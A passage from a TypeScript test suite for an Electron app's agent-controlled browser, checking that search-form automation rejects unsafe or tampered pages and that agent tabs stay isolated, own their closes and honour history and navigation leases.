          const error = await registry
            .executeSearchForm(prepared, () => authorized)
            .then(
              () => 'allowed',
              (error) => error.message
            )
          target.close()
          results.push({ scenario, error, requests })
        }
        return results
      })
      for (const result of results) {
        assert.notEqual(result.error, 'allowed', result.scenario)
        if (!['revoked', 'aborted'].includes(result.scenario))
          assert.equal(
            result.error,
            result.scenario === 'changed-query'
              ? 'browser_search_form_stale'
              : 'browser_search_form_invalid',
            result.scenario
          )
        assert.deepEqual(result.requests, ['https://www.bing.com/'], result.scenario)
      }
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'product search rejects unsafe initial forms and host-injected focus hijacking before entering the query',
  { timeout: 30_000 },
  async (context) => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-search-form-input-'))
    const fixture = nativeFixture(context, () => rm(temporary, { recursive: true, force: true }))
    const application = await fixture.launch(() => launchRegistryProbe('', temporary))
    try {
      const results = await application.evaluate(async () => {
        const state = globalThis as unknown as BrowserFixture
        await state.ready
        const registry = state.registry
        const config = {
          landingUrl: 'https://www.bing.com/',
          resultUrl: 'https://www.bing.com/search',
          inputSelector: '#sb_form_q',
          submitSelector: '#search_icon',
          queryParameter: 'q',
          fields: { form: { pattern: '^[A-Za-z0-9_-]{1,32}$', maxLength: 32 } },
        }
        const results = []
        for (const scenario of [
          'unknown-hidden',
          'prototype-field',
          'multiple-submit',
          'password',
          'readonly',
          'post',
          'charset',
          'focus',
        ]) {
          const target = await registry.createSearchTarget()
          const page = registry.agentNavigationTarget(target.tabId).contents
          const hidden =
            scenario === 'unknown-hidden'
              ? '<input type="hidden" name="extra" value="secret">'
              : scenario === 'prototype-field'
                ? '<input type="hidden" name="constructor" value="secret">'
                : ''
          const otherSubmit =
            scenario === 'multiple-submit' ? '<button type="submit">Other submit</button>' : ''
          await page.session.protocol.handle(
            'https',
            () =>
              new Response(
                `<form action="/search" method="${scenario === 'post' ? 'post' : 'get'}">
          <input id="sb_form_q" name="q" type="${scenario === 'password' ? 'password' : 'search'}"
          ${scenario === 'readonly' ? 'readonly' : ''}>
          <button id="search_icon" type="submit">Search</button>${hidden}${otherSubmit}</form>
          <input id="other" value="kept">`,
                {
                  headers: {
                    'content-type': `text/html; charset=${scenario === 'charset' ? 'windows-1252' : 'utf-8'}`,
                  },
                }
              )
          )
          await registry.agentNavigate(target.tabId, config.landingUrl, 'https://www.bing.com')
          const contents = registry.agentTarget(target.tabId).contents
          if (scenario === 'focus')
            await contents.executeJavaScriptInIsolatedWorld(1003, [
              {
                code: "document.querySelector('#sb_form_q').addEventListener('focus', () => document.querySelector('#other').focus()); null",
              },
            ])
          let inserted = 0
          const original = contents.debugger.sendCommand.bind(contents.debugger)
          contents.debugger.sendCommand = async (method, parameters) => {
            if (method === 'Input.insertText') inserted += 1
            return await original(method, parameters)
          }
          const error = await registry
            .prepareSearchForm(target.tabId, config, 'public query', new AbortController().signal)
            .then((prepared) => registry.executeSearchForm(prepared, () => true))
            .then(
              () => 'allowed',
              (error) => error.message
            )
          target.close()
          results.push({ scenario, error, inserted })
        }
        const ordinary = await registry.createAgentTarget('ordinary-session')
        const denied = await registry
          .prepareSearchForm(ordinary.tabId, config, 'public query', new AbortController().signal)
          .then(
            () => 'allowed',
            (error) => error.message
          )
        ordinary.close()
        results.push({ scenario: 'ordinary-target', error: denied, inserted: 0 })
        return results
      })
      for (const result of results) {
        assert.notEqual(result.error, 'allowed', result.scenario)
        assert.equal(result.inserted, 0, result.scenario)
      }
    } finally {
      await fixture.close()
    }
  }
)

test(
  'product search refuses same-origin and cross-origin redirects after one exact submission',
  { timeout: 30_000 },
  async (context) => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-search-form-redirect-'))
    const fixture = nativeFixture(context, () => rm(temporary, { recursive: true, force: true }))
    const application = await fixture.launch(() => launchRegistryProbe('', temporary))
    try {
      const results = await application.evaluate(async () => {
        const state = globalThis as unknown as BrowserFixture
        await state.ready
        const results = []
        for (const redirect of [
          'https://www.bing.com/other?q=query',
          'https://other.example/search?q=query',
        ]) {
          const target = await state.registry.createSearchTarget()
          const page = state.registry.agentNavigationTarget(target.tabId).contents
          const requests: string[] = []
          await page.session.protocol.handle('https', (request) => {
            requests.push(request.url)
            if (new URL(request.url).pathname !== '/')
              return new Response(null, { status: 302, headers: { location: redirect } })
            return new Response(
              '<form action="/search"><input id="query" name="q"><button id="submit" type="submit">Search</button></form>',
              { headers: { 'content-type': 'text/html; charset=utf-8' } }
            )
          })
          await state.registry.agentNavigate(
            target.tabId,
            'https://www.bing.com/',
            'https://www.bing.com'
          )
          const prepared = await state.registry.prepareSearchForm(
            target.tabId,
            {
              landingUrl: 'https://www.bing.com/',
              resultUrl: 'https://www.bing.com/search',
              inputSelector: '#query',
              submitSelector: '#submit',
              queryParameter: 'q',
              fields: {},
            },
            'query',
            new AbortController().signal
          )
          const error = await state.registry
            .executeSearchForm(prepared, () => true)
            .then(
              () => 'allowed',
              (error) => error.message
            )
          const receipt = state.registry.takeSearchRedirect(target.tabId)
          target.close()
          results.push({ error, requests, receipt })
        }
        return results
      })
      for (const result of results) {
        assert.equal(result.error, 'browser_search_submission_unknown')
        assert.equal(result.receipt, null)
        assert.deepEqual(result.requests, [
          'https://www.bing.com/',
          'https://www.bing.com/search?q=query',
        ])
      }
    } finally {
      await fixture.close()
    }
  }
)

test('product search targets are isolated from birth and close only their owned tab', async (context) => {
  const temporary = await mkdtemp(join(tmpdir(), 'browser-search-target-'))
  const fixture = nativeFixture(context, () => rm(temporary, { recursive: true, force: true }))
  const application = await fixture.launch(() => launchRegistryProbe('', temporary))
  try {
    const result = await application.evaluate(async () => {
      const state = globalThis as unknown as BrowserFixture
      await state.ready
      const registry = state.registry
      await registry.dispatch({ kind: 'open' })
      const manualId = registry.snapshot().activeTabId!
      const manual = registry.target(manualId)
      const search = await registry.createSearchTarget()
      const contents = registry.agentNavigationTarget(search.tabId).contents
      const isolated = !contents.session.isPersistent() && contents.session !== manual.session
      const publicTargets = registry.externalTabIds()
      await contents.executeJavaScriptInIsolatedWorld(1003, [
        { code: "window.open('https://example.org/'); null" },
      ])
      const tabsBeforeClose = registry.snapshot().tabs.length
      const destroyed = new Promise<void>((resolve) => contents.once('destroyed', resolve))
      search.close()
      search.close()
      await destroyed
      return {
        isolated,
        publicTargets,
        manualId,
        tabsBeforeClose,
        destroyed: contents.isDestroyed(),
        manualAlive: !manual.isDestroyed(),
        remaining: registry.snapshot().tabs.map((tab) => tab.tabId),
      }
    })
    assert.equal(result.isolated, true)
    assert.deepEqual(result.publicTargets, [result.manualId])
    assert.equal(result.tabsBeforeClose, 2)
    assert.equal(result.destroyed, true)
    assert.equal(result.manualAlive, true)
    assert.deepEqual(result.remaining, [result.manualId])
  } finally {
    await fixture.close()
  }
})

test('dialogue-created blank tabs are private from birth and remain user-closeable', async () => {
  const temporary = await mkdtemp(join(tmpdir(), 'browser-dialogue-target-'))
  const application = await launchRegistryProbe('', temporary)
  try {
    const result = await application.evaluate(async () => {
      const state = globalThis as unknown as BrowserFixture
      await state.ready
      const target = await state.registry.createAgentTarget('owner')
      const contents = state.registry.agentNavigationTarget(target.tabId).contents
      const privateFromBirth =
        !contents.session.isPersistent() && state.registry.externalTabIds().length === 0
      await state.registry.dispatch({ kind: 'close', tabId: target.tabId })
      target.close()
      return { privateFromBirth, remaining: state.registry.snapshot().tabs.length }
    })
    assert.equal(result.privateFromBirth, true)
    assert.equal(result.remaining, 0)
  } finally {
    await application.close()
    await rm(temporary, { recursive: true, force: true })
  }
})

test('agent close only closes its session-owned live entry, never manual or foreign tabs', async () => {
  const temporary = await mkdtemp(join(tmpdir(), 'browser-owned-close-'))
  const application = await launchRegistryProbe('', temporary)
  try {
    const result = await application.evaluate(async () => {
      const state = globalThis as unknown as BrowserFixture
      await state.ready
      const registry = state.registry
      const owned = await registry.createAgentTarget('owner')
      await registry.dispatch({ kind: 'open' })
      const manual = registry.snapshot().activeTabId!
      const rejects = (sessionId: string, tabId: string) => {
        try {
          registry.closeAgentTarget(sessionId, tabId)
          return false
        } catch {
          return true
        }
      }
      const foreign = rejects('other', owned.tabId)
      const manualDenied = rejects('owner', manual)
      registry.closeAgentTarget('owner', owned.tabId)
      const stale = rejects('owner', owned.tabId)
      return {
        foreign,
        manualDenied,
        stale,
        remaining: registry.snapshot().tabs.map((tab) => tab.tabId),
        manual,
      }
    })
    assert.equal(result.foreign, true)
    assert.equal(result.manualDenied, true)
    assert.equal(result.stale, true)
    assert.deepEqual(result.remaining, [result.manual])
  } finally {
    await application.close()
    await rm(temporary, { recursive: true, force: true })
  }
})

test('owned close follows the committed navigation replacement, not stale contents', async () => {
  const fixture = createServer((_incoming, response) => {
    response.end('<title>Owned page</title>')
  })
  fixture.listen(0, '127.0.0.1')
  await once(fixture, 'listening')
  const address = fixture.address()
  assert.ok(address && typeof address !== 'string')
  const origin = `http://127.0.0.1:${address.port}`
  const temporary = await mkdtemp(join(tmpdir(), 'browser-owned-navigation-'))
  const application = await launchRegistryProbe(origin, temporary)
  try {
    const result = await application.evaluate(async (_electron, url) => {
      const state = globalThis as unknown as BrowserFixture
      await state.ready
      const registry = state.registry
      const owned = await registry.createAgentTarget('owner')
      const original = registry.target(owned.tabId)
      await registry.dispatch({ kind: 'navigate', tabId: owned.tabId, input: url })
      const replaced = registry.target(owned.tabId) !== original
      registry.closeAgentTarget('owner', owned.tabId)
      return { replaced, remaining: registry.snapshot().tabs.length }
    }, origin)
    assert.equal(result.replaced, true)
    assert.equal(result.remaining, 0)
  } finally {
    await application.close()
    await rm(temporary, { recursive: true, force: true })
    fixture.closeAllConnections()
    await new Promise<void>((resolve) => fixture.close(() => resolve()))
  }
})

test(
  'real registry menu targets bind active contents instance and main-frame navigation',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-menu-target-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        const state = globalThis as unknown as BrowserFixture
        await state.ready
        const registry = state.registry
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        const contents = registry.target(tabId)
        const before = registry.menuTarget(tabId)
        contents.emit('did-start-navigation', {
          isMainFrame: false,
          isSameDocument: false,
          url: 'https://example.org/frame',
        })
        const afterSubframe = registry.menuTarget(tabId)
        contents.emit('did-start-navigation', {
          isMainFrame: true,
          isSameDocument: true,
          url: 'about:blank#section',
        })
        const afterMainFrame = registry.menuTarget(tabId)
        await registry.dispatch({ kind: 'open' })
        let inactiveRejected = false
        try {
          registry.menuTarget(tabId)
        } catch {
          inactiveRejected = true
        }
        const other = registry.menuTarget(registry.snapshot().activeTabId!)
        await registry.dispatch({ kind: 'select', tabId })
        const returned = registry.menuTarget(tabId)
        let staleRejected = false
        try {
          await registry.page({
            kind: 'zoom',
            target: {
              tabId,
              instanceId: afterMainFrame.instanceId,
              navigationId: afterMainFrame.navigationId,
            },
            factor: 1.25,
          })
        } catch {
          staleRejected = true
        }
        return {
          sameSubframe: before.navigationId === afterSubframe.navigationId,
          advancedMainFrame: afterMainFrame.navigationId === before.navigationId + 1,
          stableInstance: before.instanceId === afterMainFrame.instanceId,
          differentInstance: other.instanceId !== before.instanceId,
          inactiveRejected,
          activationAdvanced: returned.navigationId > afterMainFrame.navigationId,
          staleRejected,
        }
      })
      assert.deepEqual(result, {
        sameSubframe: true,
        advancedMainFrame: true,
        stableInstance: true,
        differentInstance: true,
        inactiveRejected: true,
        activationAdvanced: true,
        staleRejected: true,
      })
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'actual WebContents per-tab zoom mode isolates two same-origin pages and rejects unsupported levels',
  { timeout: 30_000 },
  async () => {
    const fixture = createServer((_request, response) => response.end('<title>Zoom page</title>'))
    fixture.listen(0, '127.0.0.1')
    await once(fixture, 'listening')
    const address = fixture.address()
    assert.ok(address && typeof address !== 'string')
    const origin = `http://127.0.0.1:${address.port}`
    const temporary = await mkdtemp(join(tmpdir(), 'browser-page-zoom-'))
    let application: Awaited<ReturnType<typeof _electron.launch>> | undefined
    try {
      application = await launchRegistryProbe(origin, temporary)
      const result = await application.evaluate(async (_electron, origin) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open', input: `${origin}/first` })
        const first = registry.snapshot().activeTabId!
        await registry.dispatch({ kind: 'open', input: `${origin}/second` })
        const second = registry.snapshot().activeTabId!
        const target = registry.menuTarget(second)
        const expected = {
          tabId: second,
          instanceId: target.instanceId,
          navigationId: target.navigationId,
        }
        await registry.page({ kind: 'zoom', target: expected, factor: 1.25 })
        let unsupportedRejected = false
        try {
          await registry.page({ kind: 'zoom', target: expected, factor: 1.21 })
        } catch {
          unsupportedRejected = true
        }
        const isolated = {
          first: registry.target(first).getZoomFactor(),
          second: registry.target(second).getZoomFactor(),
        }
        await registry.page({ kind: 'zoom', target: expected, factor: 1 })
        return {
          isolated,
          reset: registry.target(second).getZoomFactor(),
          modes: [registry.target(first).getZoomMode(), registry.target(second).getZoomMode()],
          unsupportedRejected,
        }
      }, origin)
      assert.deepEqual(result, {
        isolated: { first: 1, second: 1.25 },
        reset: 1,
        modes: ['isolated', 'isolated'],
        unsupportedRejected: true,
      })
    } finally {
      await application?.close()
      fixture.closeAllConnections()
      await new Promise<void>((resolve) => fixture.close(() => resolve()))
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

async function launchRegistryProbe(
  origin: string,
  temporary: string,
  privateAlias = false,
  home = join(temporary, 'home'),
  historyEnabled = false,
  nativeInput = false,
  nativeDownloads = false
) {
  const entry = join(temporary, 'main.cjs')
  if (nativeDownloads)
    await copyFile(
      process.env.SCHOLARSEED_LEASE_LIBRARY ?? join(DESKTOP_ROOT, 'out/main/lease.node'),
      join(temporary, 'lease.node')
    )
  await build({
    stdin: {
      contents: `
    import { app, BrowserWindow } from 'electron'
    import { EventEmitter } from 'node:events'
    import { writeFileSync } from 'node:fs'
    import { promises as dns } from 'node:dns'
    import { createBrowserRegistry } from './src/main/browser.ts'
    import { createDownloadBrowserTransport } from './src/main/paperdownload.ts'
    import { acquireDownloadPool, acquireFileHandoff } from './src/main/writer.ts'
    import { createBrowserReadGrants } from './src/main/grant.ts'
    import { selectStorage, publishStorage } from './src/main/storage.ts'
    app.setPath('userData', ${JSON.stringify(join(temporary, 'profile'))})
    app.setPath('sessionData', ${JSON.stringify(join(temporary, 'sessionData'))})
    app.commandLine.appendSwitch('use-mock-keychain')
    if (${nativeInput}) {
      for (const flag of ['allow-pre-commit-input', 'disable-background-timer-throttling',
        'disable-backgrounding-occluded-windows', 'disable-renderer-backgrounding', 'disable-features']) app.commandLine.removeSwitch(flag)
    }
    if (!process.env.SCHOLARSEED_HOME) throw new Error('Probe requires isolated home')
    const unexpectedPointer = () => { throw new Error('Explicit probe home must not read pointer') }
    publishStorage(selectStorage('browser-probe', {
      pin: unexpectedPointer, readAt: unexpectedPointer, release: unexpectedPointer
    }))
    globalThis.downloadItem = (url, onSave) => {
      const item = Object.assign(new EventEmitter(), {
        getURLChain: () => [url],
        getURL: () => url,
        getFilename: () => 'file.txt',
        setSaveDialogOptions: onSave,
        cancel: () => item.emit('done', {}, 'cancelled'),
      })
      return item
    }
    globalThis.createSearchGrants = createBrowserReadGrants
    globalThis.createDownloadTransport = options => createDownloadBrowserTransport({
      ...options,
      claimPool: () => acquireDownloadPool(require('./lease.node'), ${JSON.stringify(join(temporary, 'coordination'))}, ${JSON.stringify(join(temporary, 'pool'))}),
      handoff: (source, destination) => acquireFileHandoff(require('./lease.node'), ${JSON.stringify(join(temporary, 'coordination'))}, source, destination),
    })
    globalThis.finishDownload = async (popup = false) => {
      const registry = globalThis.registry
      const tab = registry.snapshot().tabs.find(tab => registry.isDownloadTarget(tab.tabId))
      if (!tab) throw new Error('No download page')
      const contents = registry.target(tab.tabId)
      const original = contents.getURL
      contents.getURL = () => 'https://example.org/'
      const emit = target => {
        const item = globalThis.downloadItem('https://example.org/paper.pdf', () => {})
        item.getTotalBytes = item.getReceivedBytes = () => 12
        item.setSavePath = path => writeFileSync(path, '%PDF-fixture')
        target.session.emit('will-download', { preventDefault() { throw new Error('Download rejected') } }, item, target)
        setImmediate(() => item.emit('done', {}, 'completed'))
      }
      try {
        if (!popup) emit(contents)
        else {
          const prototype = Object.getPrototypeOf(contents)
          const originalLoad = prototype.loadURL
          let reached
          const dispatched = new Promise(resolve => { reached = resolve })
          prototype.loadURL = async function(url) {
            if (url !== 'https://example.org/paper.pdf' || this === contents) return originalLoad.call(this, url)
            emit(this)
            reached()
          }
          try {
            await contents.executeJavaScript("window.open('https://example.org/paper.pdf'); void 0", true)
            await dispatched
          } finally { prototype.loadURL = originalLoad }
        }
      } finally { contents.getURL = original }
    }
    globalThis.ready = app.whenReady().then(() => {
      if (${JSON.stringify(privateAlias)}) {
        const originalLookup = dns.lookup
        globalThis.privateLookupCount = 0
        dns.lookup = (hostname, options) => hostname === 'private-alias.example'
          ? (globalThis.privateLookupCount++, Promise.resolve([{ address: '127.0.0.1', family: 4 }]))
          : originalLookup(hostname, options)
      }
      const window = new BrowserWindow({ show: false })
      globalThis.browserWindow = window
      globalThis.pageFocusCount = 0
      globalThis.logs = []
      globalThis.throwSearchLogs = false
      globalThis.publishedSnapshots = 0
      globalThis.visibilityChanges = 0
      globalThis.registry = createBrowserRegistry(window, { apiBase: ${JSON.stringify(origin)}, publish() { globalThis.publishedSnapshots++ }, onVisibilityChanged() { globalThis.visibilityChanges++ }, log(message) {
        globalThis.logs.push(message)
        if (globalThis.throwSearchLogs && message.startsWith('[browser-search-')) throw new Error('diagnostic sink unavailable')
      },
        onPageFocus: () => { globalThis.pageFocusCount++ },
        historyAgentUseRevision: () => ${historyEnabled ? '1' : 'null'} })
    })
  `,
      resolveDir: DESKTOP_ROOT,
    },
    outfile: entry,
    platform: 'node',
    format: 'cjs',
    bundle: true,
    external: ['electron', './lease.node'],
  })
  const environment = Object.fromEntries(
    Object.entries(process.env).filter((entry): entry is [string, string] => entry[1] !== undefined)
  )
  delete environment.ELECTRON_RUN_AS_NODE
  environment.SCHOLARSEED_HOME = home
  return _electron.launch({ args: [entry], env: environment, timeout: 20_000 })
}

test(
  'real Electron history clear waits for an Agent result response lease',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-history-clear-lease-'))
    const application = await launchRegistryProbe(
      '',
      temporary,
      false,
      join(temporary, 'home'),
      true
    )
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        const owner = {}
        registry.historyAgent.watchOwner(owner, new Promise<void>(() => {}))
        const scope = {
          sessionId: 'session',
          instanceId: 'instance',
          productTurnId: 'product-turn',
          turnId: 'turn',
          generation: 1,
          interruptGeneration: 0,
          lifecycleEpoch: 1,
        }
        const proof = registry.historyAgent.prepare({
          scope,
          requestId: 'request',
          search: 'private',
          offset: 0,
          limit: 1,
          intent: 'Find prior visit',
        })
        registry.historyAgent.grant({
          scope,
          requestId: 'request',
          proofId: proof.proofId,
          queryDigest: proof.queryDigest,
          historyRevision: proof.historyRevision,
          expiresAt: proof.expiresAt,
        })
        registry.historyAgent.execute({
          scope,
          requestId: 'request',
          proofId: proof.proofId,
          owner,
        })
        let settled = false
        const clearing = registry.clearData({ kind: 'clear-history' }).then(() => {
          settled = true
        })
        await new Promise((resolve) => setTimeout(resolve, 25))
        const blocked = !settled
        registry.historyAgent.complete({ scope, requestId: 'request', proofId: proof.proofId })
        await clearing
        return { blocked, settled }
      })
      assert.deepEqual(result, { blocked: true, settled: true })
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'real Electron browser disposal waits for the old history response lease',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-history-dispose-lease-'))
    const application = await launchRegistryProbe(
      '',
      temporary,
      false,
      join(temporary, 'home'),
      true
    )
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        const owner = {}
        registry.historyAgent.watchOwner(owner, new Promise<void>(() => {}))
        const scope = {
          sessionId: 'session',
          instanceId: 'instance',
          productTurnId: 'product-turn',
          turnId: 'turn',
          generation: 1,
          interruptGeneration: 0,
          lifecycleEpoch: 1,
        }
        const proof = registry.historyAgent.prepare({
          scope,
          requestId: 'request',
          search: 'private',
          offset: 0,
          limit: 1,
          intent: 'Find prior visit',
        })
        registry.historyAgent.grant({
          scope,
          requestId: 'request',
          proofId: proof.proofId,
          queryDigest: proof.queryDigest,
          historyRevision: proof.historyRevision,
          expiresAt: proof.expiresAt,
        })
        registry.historyAgent.execute({
          scope,
          requestId: 'request',
          proofId: proof.proofId,
          owner,
        })
        let settled = false
        const disposing = registry.dispose().then(() => {
          settled = true
        })
        await new Promise((resolve) => setTimeout(resolve, 1_000))
        const blocked = !settled
        registry.historyAgent.complete({ scope, requestId: 'request', proofId: proof.proofId })
        await disposing
        return { blocked, settled }
      })
      assert.deepEqual(result, { blocked: true, settled: true })
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'external CDP target access excludes Agent-isolated tabs after context swap',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-external-target-isolation-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        const manualVisible = registry.externalTabIds().includes(tabId)
        const manualTarget = registry.externalTarget(tabId) === registry.target(tabId)
        const prototype = Object.getPrototypeOf(registry.target(tabId)) as {
          loadURL: (url: string) => Promise<void>
        }
        const originalLoad = prototype.loadURL
        try {
          prototype.loadURL = async function (this: Electron.WebContents, url: string) {
            Object.defineProperty(this, 'getURL', { value: () => url, configurable: true })
            this.emit('did-navigate', {} as Electron.Event, url, 200)
            this.emit('dom-ready')
          }
          await registry.agentNavigate(tabId, 'https://example.org/page', 'https://example.org')
        } finally {
          prototype.loadURL = originalLoad
        }
        const agentVisible = registry.externalTabIds().includes(tabId)
        let externalTargetDenied = false
        let externalAttachDenied = false
        try {
          registry.externalTarget(tabId)
        } catch {
          externalTargetDenied = true
        }
        try {
          registry.attachExternal(tabId)
        } catch {
          externalAttachDenied = true
        }
        return {
          manualVisible,
          manualTarget,
          agentVisible,
          externalTargetDenied,
          externalAttachDenied,
        }
      })
      assert.deepEqual(result, {
        manualVisible: true,
        manualTarget: true,
        agentVisible: false,
        externalTargetDenied: true,
        externalAttachDenied: true,
      })
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

function portOpen(port: number): Promise<boolean> {
  return new Promise((resolve) => {
    const socket = connect(port, '127.0.0.1')
    socket.once('connect', () => {
      socket.destroy()
      resolve(true)
    })
    socket.once('error', () => resolve(false))
  })
}

test(
  'page focus follows current registry ownership after staged promotion',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-overlay-focus-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        const state = globalThis as unknown as BrowserFixture & { pageFocusCount: number }
        await state.ready
        const { registry } = state
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        const initial = registry.target(tabId)
        initial.emit('focus')
        const registered = state.pageFocusCount
        const prototype = Object.getPrototypeOf(initial) as {
          loadURL: (url: string) => Promise<void>
        }
        const original = prototype.loadURL
        let stagedCount = -1
        prototype.loadURL = async function (this: WebContents, url: string) {
          Object.defineProperty(this, 'getURL', { value: () => url, configurable: true })
          this.emit('focus')
          stagedCount = state.pageFocusCount
          this.emit('did-start-navigation', { isMainFrame: true, isSameDocument: false, url })
          this.emit('did-frame-navigate', {}, url, 200, 'OK', true, 0, 0)
          this.emit('dom-ready')
        }
        try {
          await registry.agentNavigate(tabId, 'https://example.org/page', 'https://example.org')
        } finally {
          prototype.loadURL = original
        }
        const promoted = registry.target(tabId)
        promoted.emit('focus')
        return {
          registered,
          stagedCount,
          promoted: state.pageFocusCount,
          replaced: promoted !== initial,
        }
      })
      assert.deepEqual(result, { registered: 1, stagedCount: 1, promoted: 2, replaced: true })
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'real Electron registry invalidates Agent grants on reload and tab close',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-grant-invalidation-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const registry = (globalThis as unknown as BrowserFixture).registry
        const invalidated: string[] = []
        const unsubscribe = registry.onAgentTargetInvalidated((tabId) => invalidated.push(tabId))
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        await registry.dispatch({ kind: 'reload', tabId })
        const afterReload = invalidated.length
        await registry.dispatch({ kind: 'close', tabId })
        unsubscribe()
        return { tabId, invalidated, afterReload }
      })
      assert.ok(result.afterReload >= 1)
      assert.ok(result.invalidated.length > result.afterReload)
      assert.ok(result.invalidated.every((tabId) => tabId === result.tabId))
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test('registry distinguishes document invalidation from explicit authority revocation', async () => {
  const temporary = await mkdtemp(join(tmpdir(), 'browser-invalidation-reason-'))
  const application = await launchRegistryProbe('', temporary)
  try {
    const result = await application.evaluate(async () => {
      const state = globalThis as unknown as BrowserFixture
      await state.ready
      const target = await state.registry.createAgentTarget('owner')
      const events: unknown[][] = []
      const unsubscribe = state.registry.onAgentTargetInvalidated((...args) => events.push(args))
      const contents = state.registry.agentNavigationTarget(target.tabId).contents
      contents.emit('did-navigate-in-page', {}, 'https://example.org/', true)
      const navigation = events.splice(0)
      await state.registry.dispatch({ kind: 'close', tabId: target.tabId })
      const cancellation = events.splice(0)
      unsubscribe()
      target.close()
      return { tabId: target.tabId, navigation, cancellation }
    })
    assert.deepEqual(result.navigation, [[result.tabId, 'external', 'navigation']])
    assert.deepEqual(result.cancellation, [[result.tabId, 'external', 'authority']])
  } finally {
    await application.close()
    await rm(temporary, { recursive: true, force: true })
  }
})

test(
  'cancelled Agent navigation stays unknown until its issued load reaches a terminal result',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-agent-navigation-cancel-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        const contents = registry.target(tabId)
        const prototype = Object.getPrototypeOf(contents) as {
          loadURL: (url: string) => Promise<void>
          stop: () => void
        }
        const originalLoad = prototype.loadURL
        const originalStop = prototype.stop
        let issued!: () => void
        let finishLoad!: () => void
        const started = new Promise<void>((resolve) => {
          issued = resolve
        })
        const loading = new Promise<void>((resolve) => {
          finishLoad = resolve
        })
        let stopped = 0
        prototype.loadURL = () => {
          issued()
          return loading
        }
        prototype.stop = () => {
          stopped += 1
        }
        const navigation = registry
          .agentNavigate(tabId, 'https://example.org/', 'https://example.org')
          .then(
            () => 'succeeded',
            (error) => (error as Error).message
          )
        await started
        registry.cancelAgentNavigation(tabId)
        const beforeTerminal = await Promise.race([
          navigation.then(() => 'settled'),
          new Promise<'pending'>((resolve) => setTimeout(() => resolve('pending'), 100)),
        ])
        finishLoad()
        const outcome = await navigation
        prototype.loadURL = originalLoad
        prototype.stop = originalStop
        return { beforeTerminal, stopped, outcome }
      })
      assert.deepEqual(result, {
        beforeTerminal: 'pending',
        stopped: 1,
        outcome: 'navigation_outcome_unknown',
      })
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'Agent navigation retains a load failure cause after dom-ready without claiming success',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-agent-network-cause-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        const prototype = Object.getPrototypeOf(registry.target(tabId)) as {
          loadURL: (url: string) => Promise<void>
        }
        const originalLoad = prototype.loadURL
        prototype.loadURL = function (this: Electron.WebContents, url: string) {
          Object.defineProperty(this, 'getURL', { value: () => url, configurable: true })
          this.emit('dom-ready')
          return Promise.reject(
            Object.assign(new Error('load failed'), { code: 'ERR_INTERNET_DISCONNECTED' })
          )
        }
        try {
          await registry.agentNavigate(tabId, 'https://example.org/', 'https://example.org')
          return { message: 'unexpected_success', code: null }
        } catch (error) {
          return {
            message: (error as Error).message,
            code: ((error as Error).cause as { code?: string } | undefined)?.code ?? null,
          }
        } finally {
          prototype.loadURL = originalLoad
        }
      })
      assert.deepEqual(result, {
        message: 'navigation_outcome_unknown',
        code: 'ERR_INTERNET_DISCONNECTED',
      })
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'Agent-owned navigation invalidates read targets without revoking its issued load',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-agent-navigation-revoke-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
